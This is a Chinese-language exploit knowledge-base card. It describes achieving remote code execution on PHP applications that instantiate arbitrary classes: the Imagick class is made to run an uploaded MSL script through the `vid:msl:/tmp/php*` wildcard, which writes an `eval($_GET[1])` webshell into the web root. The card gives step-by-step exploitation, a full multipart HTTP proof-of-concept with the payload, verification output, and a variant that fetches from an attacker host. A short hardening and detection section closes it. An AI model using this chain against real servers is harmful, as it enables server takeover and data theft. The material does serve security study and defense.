---
id: web-php-rce-imagick-vid-msl-upload-temp-file-webshell
title: Imagick 任意对象实例化借 vid:msl:/tmp/php* 通配上传临时文件执行 MSL：inline data 图像附带 PHP 代码经 write 落 webshell
type: scenario
domain: web
path: web/php/rce
technique: imagick-vid-msl-glob-upload-tempfile-inline-ppm-write-webshell
tags:
- php
- imagick
- imagemagick
- msl
- vid
- arbitrary-object-instantiation
- file-write
- webshell
- file-upload
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1163
  verified_at: '2026-12-13T14:22:08+08:00'
  notes: 已对照原文全文与6张截图核对：任意对象实例化、vid:msl:/tmp/php* 通配上传临时文件、inline data 的 P6 头附带 PHP、write 落盘与 phpinfo 执行证据链均与原文一致，与既有 ReflectionClass MSL 卡为不同通道
url: /docs/web/php/rce/web-php-rce-imagick-vid-msl-upload-temp-file-webshell/
draft: false
kb_aliases:
- Imagick 写 webshell
- vid:msl 临时文件通配
- MSL vid 协议包含
- Imagick 任意对象实例化
- msl 脚本写 shell
- 上传临时文件 MSL 包含
- inline data 图像写马
---

## 一句话结论

当 PHP 应用用请求参数实例化任意类（如 `new $a($b)`，`a=Imagick&b=...`）时，把构造参数设为 `vid:msl:/tmp/php*`，ImageMagick 的 `vid:` coder 会用通配符把 PHP 上传临时文件（内容即攻击者 multipart 提交的 MSL 脚本）当作 MSL 脚本加载；脚本内 `<read filename="inline:data://image/...;base64,...">` 读入一段“P6 头 + PHP 代码”的数据，再 `<write filename="/var/www/html/1.php">` 原样写出，即可在 Web 目录落地 webshell。

## 原理

- **任意对象实例化是前提**：应用把类名与构造参数交给 `new $a($b)`（或 `ReflectionClass::newInstanceArgs`）且无白名单时，攻击者可实例化 `Imagick`。`Imagick::__construct()` 的 `files` 参数接受路径、URL 与 ImageMagick coder 伪协议——先用 `http://attacker/test.svg` 即可从回连确认参数可控。
- **MSL 与 vid 通配符**：`msl:` coder 把目标文件当作 Magick Scripting Language XML 执行 `<read>`/`<write>` 等指令；`vid:` coder 在 `ExpandFilenames` 阶段接受通配符掩码并展开为文件路径列表。两者组合 `vid:msl:/tmp/php*` 表示“把匹配 `/tmp/php*` 的文件都按 MSL 读取”——而 PHP 处理 multipart 请求时，上传的文件部分在业务代码执行前就被落盘为 `/tmp/phpXXXXXX`，其内容攻击者完全可控（文件名/表单字段不限）。这样无需知道临时文件的随机名，就能把整段 MSL 脚本“喂”给 ImageMagick。
- **inline data 载入带毒图像**：MSL 的 `<read filename="inline:data://image/x-portable-anymap;base64,...">` 从 data URI 解码图像。载荷以最小 P6（PPM）头开头（`P6\n9 9\n255\n`，宽高 9x9、maxval 255），其后追加 `<?php eval($_GET[1]);?>` 等 PHP 代码；P6 解码器只消费声明尺寸的像素数据，尾部多余字节随图像数据保留，`<write filename="/var/www/html/1.php">` 落盘后文件内容为“P6 头 + PHP 代码”。
- **为什么 PHP 仍会执行**：写出的文件以 `P6 9 9 255` 等纯文本行开头，PHP 解释器在 `<?php` 之前的非 PHP 文本被当作 HTML 原样输出，遇到 `<?php` 即进入代码模式执行——文件头不影响 webshell 生效。
- **观察到的完整证据链**：远程 URL 回连（Imagick 构造参数可控）→ `vid:msl:/tmp/php*` 加载上传的 MSL（PT Security 示例中 MSL 读取攻击者 HTTP 上的 `positive.png` 并写 `/var/lib/ldap-account-manager/tmp/positive.php`）→ 本地复现把 `<write>` 指向 `/var/www/html/1.php`，`cat` 确认内容为 P6 头 + PHP 代码，请求 `1.php?1=phpinfo();` 成功执行。

## 触发条件

- 应用存在用户可控的任意类实例化（`new $a($b)`、`ReflectionClass::newInstanceArgs`、模块/插件按参数反射实例化等），类名与构造参数均无白名单。
- PHP 安装 Imagick 扩展（PECL imagick 2/3），且 ImageMagick 的 `policy.xml` 未禁用 MSL、`vid:`/`inline:` 等 coder 与伪协议（默认安装常可用）。
- PHP 上传临时目录固定可猜（Linux 默认 `/tmp/php*`），Web 进程可读；攻击者能提交 multipart 文件部分（任何字段名/文件名，内容为 MSL XML）。
- Web 目录对 PHP 进程可写，`<write>` 目标路径存在或可创建。

## 利用步骤

1. 验证实例化：构造 `?a=Imagick&b=http://<回连主机>/test.svg`，观察回连日志中的 `GET /test.svg`，确认构造参数可控且支持远程 scheme。
2. 构造 MSL：`<read>` 读 `inline:data://image/x-portable-anymap;base64,<P6 头+PHP 代码>`，`<write>` 指向可访问的 Web 路径（如 `/var/www/html/1.php`）。
3. 发送 multipart 请求：一个文件部分（如 `name="swarm"; filename="swarm.msl"`）内容为上述 MSL XML；URL 参数 `b=vid:msl:/tmp/php*`。PHP 先把文件部分写入 `/tmp/phpXXXXXX`，Imagick 随即以 vid 通配符命中它并按 MSL 执行。
4. 访问写入的 `1.php?1=<命令>` 验证代码执行；如写路径不可写，先用 MSL `<read>` 读文件/列出信息，换可写路径重试。
5. 若一次未命中（临时目录另有 php* 文件），可调整通配范围（如 `/tmp/php*` 本身会遍历全部匹配项），必要时多次提交。

## PoC

```http
POST /?a=Imagick&b=vid:msl:/tmp/php* HTTP/1.1
Host: target:8080
Content-Type: multipart/form-data; boundary=------------------------c32aaddf3d8fd979
Content-Length: 710

--------------------------c32aaddf3d8fd979
Content-Disposition: form-data; name="swarm"; filename="swarm.msl"
Content-Type: application/octet-stream

<?xml version="1.0" encoding="UTF-8"?>
<image>
 <read filename="inline:data://image/x-portable-anymap;base64,UDYKOSA5CjI1NQoAAAAA...AADw/cGhwIGV2YWwoJF9HRVRbMV0pOz8+fD...==" />
 <write filename="/var/www/html/1.php" />
</image>
--------------------------c32aaddf3d8fd979--
```

base64 解码后的图像数据结构（P6 头 9x9、像素占位后接 PHP 代码）：

```text
P6
9 9
255
<pixel bytes...><?php eval($_GET[1]);?>|O:8:"backdoor":2:{...}
```

写入结果与验证（原文实测）：

```text
root@target:/var/www/html# cat 1.php
P6
9 9
255
<?php eval($_GET[1]);?>|O:8:"backdoor":...

GET /1.php?1=phpinfo();   -> PHP Version 7.4.30（imagick 已加载）
```

说明：`O:8:"backdoor"...` 是原文 base64 中拼接的另一段序列化数据（用于题目场景的二次利用），对“MSL 写 webshell”本身非必需；核心是 P6 头后追加任意 PHP 代码。远程 MSL 变体（PT Security 示例）：`b=vid:msl:/tmp/php*` + MSL 内 `<read filename="http://attacker/positive.png"/><write filename="/var/lib/ldap-account-manager/tmp/positive.php"/>`。

## 变体与关联

- **同前提不同 MSL 形态**：`[[web-php-reflectionclass-newinstanceargs-imagick-msl-webshell]]` 直接把 MSL 字符串作为构造参数并用 `gray:` 精确写字节；本卡的区别是 MSL 经上传临时文件 + `vid:` 通配符引入（无法直接传 MSL 字符串时的替代通道），载荷用 `inline:` data URI + PPM 尾部附加 PHP。
- **Imagick 构造参数的其他利用**：`http://` 远程 URL 做 SSRF/回连验证；`text:` coder 读文件（`[[web-generic-file-upload-svg-imagemagick-text-protocol-file-read]]`）。
- **老版本命令注入**：ImageTragick 的 MVG 链 `[[web-php-rce-imagemagick-cve-2016-3714-mvg-command-injection]]`，与本卡“借 MSL 写文件”不同。
- **防御绕不过 policy**：MSL/`vid:`/`inline:` 被 `policy.xml` 禁用时本链失效，可改用其他 coder 或类实例化面（如 `Imagick` 的 `ephemeral:`/`msl:` 直接路径）。

## 检测与防御

- **修复**：禁止把用户输入传给 `new $class(...)`/`ReflectionClass`；必须动态构造时使用严格类名白名单与构造参数格式校验（Imagick 参数禁止含 `msl:`/`vid:`/`inline:`/`data:` 等 scheme）。
- **ImageMagick 加固**：`policy.xml` 禁用 MSL、VID、INLINE 等 coder（`<policy domain="coder" rights="none" pattern="{MSL,VID,INLINE}"/>`），限制 `delegates.xml` 外部命令；保持版本更新。
- **系统层**：上传临时目录（`upload_tmp_dir`）与 Web 目录隔离、Web 目录对 PHP 进程只读；`open_basedir` 限制 `/tmp` 之外路径；不需要图像处理时禁用 imagick 扩展。
- **检测**：请求参数中出现 `vid:`、`msl:`、`inline:data:`、`/tmp/php` 通配符；上传内容为 `<image><read .../><write .../>` MSL 结构；Web 目录出现以 `P6` 等图像头开头且含 `<?php` 的新文件；ImageMagick 进程读取 `/tmp/php*` 的异常行为。
